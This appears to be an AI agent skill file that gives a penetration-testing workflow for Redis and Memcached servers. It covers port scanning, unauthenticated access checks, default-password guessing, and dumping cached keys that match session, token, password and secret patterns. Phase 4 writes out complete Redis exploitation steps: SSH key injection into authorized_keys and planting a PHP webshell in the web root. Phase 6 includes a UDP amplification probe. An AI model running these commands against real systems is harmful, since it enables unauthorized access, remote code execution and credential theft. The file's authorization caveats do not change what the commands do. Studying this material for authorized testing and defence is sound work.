---
name: redis-memcached-enumeration
description: >
  Redis unauthenticated access (redis-cli INFO/CONFIG/KEYS), Memcached stat/dump
  commands, extracting cached data, Redis module listing, identifying writable
  Redis instances, Memcached amplification. Use when enumerating Redis or
  Memcached instances or extracting cached data.
---

# Redis and Memcached Enumeration

## Purpose

Enumerate Redis and Memcached in-memory data stores to identify unauthenticated
access, extract cached data including session tokens and credentials, assess
write capabilities, and identify exploitation paths such as Redis RCE via module
loading or SSH key injection. These services are frequently deployed without
authentication and can contain highly sensitive runtime data, making them
critical targets during penetration tests.

## Prerequisites

- Network access to target ports (Redis: TCP 6379, Memcached: TCP/UDP 11211)
- Tools installed: redis-cli, nmap, memcstat, memccat (libmemcached-tools),
  netcat/nc, telnet, metasploit framework, python3
- Understanding of Redis data structures (strings, lists, sets, hashes, sorted sets)
- Understanding of Memcached protocol (text and binary)
- Target IP addresses or ranges

## Core Workflow

### Phase 1: Service Discovery

Identify Redis and Memcached instances on the network.

1. Scan for Redis and Memcached ports:
   ```
   nmap -p 6379,11211 --open -sV -oA cache-discovery <target-range>
   ```

2. Scan for Redis on non-standard ports:
   ```
   nmap -p 6379,6380,6381,16379,26379 --open -sV <target-range>
   ```

3. Scan for Memcached including UDP:
   ```
   nmap -p 11211 -sT -sU --open -sV <target-range>
   ```

4. Nmap Redis info script:
   ```
   nmap -p 6379 --script redis-info -oN redis-info.txt <target>
   ```

5. Nmap Redis brute-force (if auth is enabled):
   ```
   nmap -p 6379 --script redis-brute -oN redis-brute.txt <target>
   ```

6. Banner grab Redis:
   ```
   echo "INFO" | nc -nv <target> 6379
   ```

7. Banner grab Memcached:
   ```
   echo "stats" | nc -nv <target> 11211
   ```

### Phase 2: Redis Unauthenticated Access Testing

Test for unauthenticated Redis access and enumerate server configuration.

1. Connect with redis-cli and test access:
   ```
   redis-cli -h <target> -p 6379
   ```

2. Retrieve server information:
   ```
   redis-cli -h <target> INFO
   ```

3. Retrieve specific INFO sections:
   ```
   redis-cli -h <target> INFO server
   redis-cli -h <target> INFO clients
   redis-cli -h <target> INFO memory
   redis-cli -h <target> INFO keyspace
   redis-cli -h <target> INFO replication
   ```

4. Enumerate configuration:
   ```
   redis-cli -h <target> CONFIG GET *
   ```

5. Check specific dangerous configuration options:
   ```
   redis-cli -h <target> CONFIG GET dir
   redis-cli -h <target> CONFIG GET dbfilename
   redis-cli -h <target> CONFIG GET requirepass
   redis-cli -h <target> CONFIG GET rename-command
   redis-cli -h <target> CONFIG GET slave-read-only
   ```

6. Check database size and keyspaces:
   ```
   redis-cli -h <target> DBSIZE
   redis-cli -h <target> INFO keyspace
   ```

7. List all keys (use with caution on large instances):
   ```
   redis-cli -h <target> KEYS "*"
   ```

8. Scan keys safely (cursor-based iteration):
   ```
   redis-cli -h <target> SCAN 0 COUNT 100
   ```

9. If authentication is required, test common passwords:
   ```
   redis-cli -h <target> -a "redis"
   redis-cli -h <target> -a "password"
   redis-cli -h <target> -a ""
   ```

### Phase 3: Redis Data Extraction

Extract sensitive data from Redis databases.

1. Extract values by type:
   ```
   redis-cli -h <target> TYPE <key-name>
   redis-cli -h <target> GET <key-name>           # strings
   redis-cli -h <target> LRANGE <key-name> 0 -1   # lists
   redis-cli -h <target> SMEMBERS <key-name>       # sets
   redis-cli -h <target> HGETALL <key-name>        # hashes
   ```

6. Extract sorted set values:
   ```
   redis-cli -h <target> ZRANGE <key-name> 0 -1 WITHSCORES
   ```

7. Search for session-related keys:
   ```
   redis-cli -h <target> KEYS "*session*"
   redis-cli -h <target> KEYS "*token*"
   redis-cli -h <target> KEYS "*auth*"
   redis-cli -h <target> KEYS "*user*"
   redis-cli -h <target> KEYS "*pass*"
   redis-cli -h <target> KEYS "*secret*"
   ```

8. Check multiple databases (Redis supports db 0-15):
   ```
   for db in $(seq 0 15); do
     COUNT=$(redis-cli -h <target> -n $db DBSIZE)
     echo "DB ${db}: ${COUNT}"
   done
   ```

### Phase 4: Redis Write Access and Exploitation Paths

Identify write capabilities and potential exploitation vectors.

1. Test write access:
   ```
   redis-cli -h <target> SET pentest:test "write-access-confirmed"
   redis-cli -h <target> GET pentest:test
   redis-cli -h <target> DEL pentest:test
   ```

2. Check for module loading capability:
   ```
   redis-cli -h <target> MODULE LIST
   redis-cli -h <target> CONFIG GET enable-module-command
   ```

3. SSH key injection via Redis (if dir is writable to .ssh):
   ```
   # Generate key payload
   (echo -e "\n\n"; cat ~/.ssh/id_rsa.pub; echo -e "\n\n") > /tmp/redis-ssh.txt
   redis-cli -h <target> CONFIG SET dir /home/<user>/.ssh
   redis-cli -h <target> CONFIG SET dbfilename authorized_keys
   cat /tmp/redis-ssh.txt | redis-cli -h <target> -x SET pentest:sshkey
   redis-cli -h <target> SAVE
   ```
   Note: Only perform this if explicitly authorized.

4. Webshell via Redis (if web root is writable):
   ```
   redis-cli -h <target> CONFIG SET dir /var/www/html
   redis-cli -h <target> CONFIG SET dbfilename shell.php
   redis-cli -h <target> SET pentest:shell "<?php system($_GET['cmd']); ?>"
   redis-cli -h <target> SAVE
   ```
   Note: Only perform this if explicitly authorized.

5. Check for Redis Sentinel or Cluster:
   ```
   redis-cli -h <target> -p 26379 SENTINEL masters
   redis-cli -h <target> CLUSTER INFO
   redis-cli -h <target> CLUSTER NODES
   ```

6. Check replication status (identify master/slave topology):
   ```
   redis-cli -h <target> INFO replication
   ```

7. Metasploit Redis scanner:
   ```
   msfconsole -q -x "use auxiliary/scanner/redis/redis_server; \
     set RHOSTS <target>; run; exit"
   ```

### Phase 5: Memcached Enumeration

Enumerate Memcached instances and extract cached data.

1. Connect and retrieve stats:
   ```
   echo "stats" | nc -nv <target> 11211
   ```

2. Retrieve detailed statistics:
   ```
   echo "stats items" | nc -nv <target> 11211
   ```

3. Retrieve slab statistics:
   ```
   echo "stats slabs" | nc -nv <target> 11211
   ```

4. Retrieve settings:
   ```
   echo "stats settings" | nc -nv <target> 11211
   ```

5. Dump cached keys (per slab class):
   ```
   echo "stats cachedump 1 100" | nc -nv <target> 11211
   echo "stats cachedump 2 100" | nc -nv <target> 11211
   echo "stats cachedump 3 100" | nc -nv <target> 11211
   ```

6. Retrieve specific cached values:
   ```
   echo "get <key-name>" | nc -nv <target> 11211
   ```

7. Enumerate all slabs and dump keys:
   ```
   for slab in $(seq 1 42); do
     echo "=== Slab ${slab} ==="
     echo "stats cachedump ${slab} 100" | nc -w2 <target> 11211
   done > memcached-keys.txt
   ```

8. Use memcstat and memccat for connection testing:
   ```
   memcstat --servers=<target>:11211
   memccat --servers=<target>:11211 <key-name>
   ```

### Phase 6: Memcached Security Assessment

Assess Memcached for amplification abuse and security misconfigurations.

1. Check for UDP access (amplification vector):
   ```
   echo -ne "\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n" | \
     nc -u -w2 <target> 11211
   ```

2. Nmap Memcached info and version check:
   ```
   nmap -p 11211 --script memcached-info -oN memcached-info.txt <target>
   echo "version" | nc -nv <target> 11211
   ```

3. Test for SASL authentication:
   ```
   echo "stats" | nc -nv <target> 11211
   # If "ERROR" is returned, SASL may be enabled
   ```

4. Search for sensitive data patterns in cached items:
   ```
   for slab in $(seq 1 42); do
     KEYS=$(echo "stats cachedump ${slab} 1000" | nc -w2 <target> 11211 | \
       grep "ITEM" | awk '{print $2}')
     for key in $KEYS; do
       VALUE=$(echo "get ${key}" | nc -w2 <target> 11211)
       echo "${key}: ${VALUE}" | grep -iE "session|token|password|secret|api.key"
     done
   done
   ```

5. Clean up test data:
   ```
   redis-cli -h <target> DEL pentest:test
   # Memcached: document any keys set during testing
   ```

## Quick Reference

| Task                          | Command                                              |
|-------------------------------|------------------------------------------------------|
| Discover Redis/Memcached      | `nmap -p 6379,11211 --open <range>`                  |
| Redis no-auth test            | `redis-cli -h <target> INFO`                         |
| Redis all keys                | `redis-cli -h <target> KEYS "*"`                     |
| Redis config dump             | `redis-cli -h <target> CONFIG GET *`                 |
| Redis module list             | `redis-cli -h <target> MODULE LIST`                  |
| Memcached stats               | `echo "stats" \| nc <target> 11211`                  |
| Memcached key dump            | `echo "stats cachedump 1 100" \| nc <target> 11211`  |
| Memcached get value           | `echo "get <key>" \| nc <target> 11211`              |
| Nmap Redis info               | `nmap -p6379 --script redis-info <target>`           |
| Nmap Memcached info           | `nmap -p11211 --script memcached-info <target>`      |
| Redis brute-force             | `nmap -p6379 --script redis-brute <target>`          |

## Constraints

- Always operate within the authorized scope of engagement.
- Redis KEYS command on large instances can block the server; use SCAN instead.
- Writing to Redis (SSH key injection, webshell) is a high-impact action; obtain
  explicit authorization before proceeding.
- Always clean up test keys written to Redis during enumeration.
- Memcached "stats cachedump" has been removed in newer versions (1.4.31+);
  alternative extraction methods may be needed.
- UDP-based Memcached access is a DDoS amplification vector; report but do not
  exploit for amplification.
- Extracted session tokens and credentials should be handled according to
  engagement rules for sensitive data.
- Large data extraction from cache services can impact application performance.
- Redis Cluster and Sentinel configurations may redirect to other nodes;
  enumerate the full topology.
- Document all accessible instances, authentication status, sensitive data
  found, and exploitation paths for the engagement report.
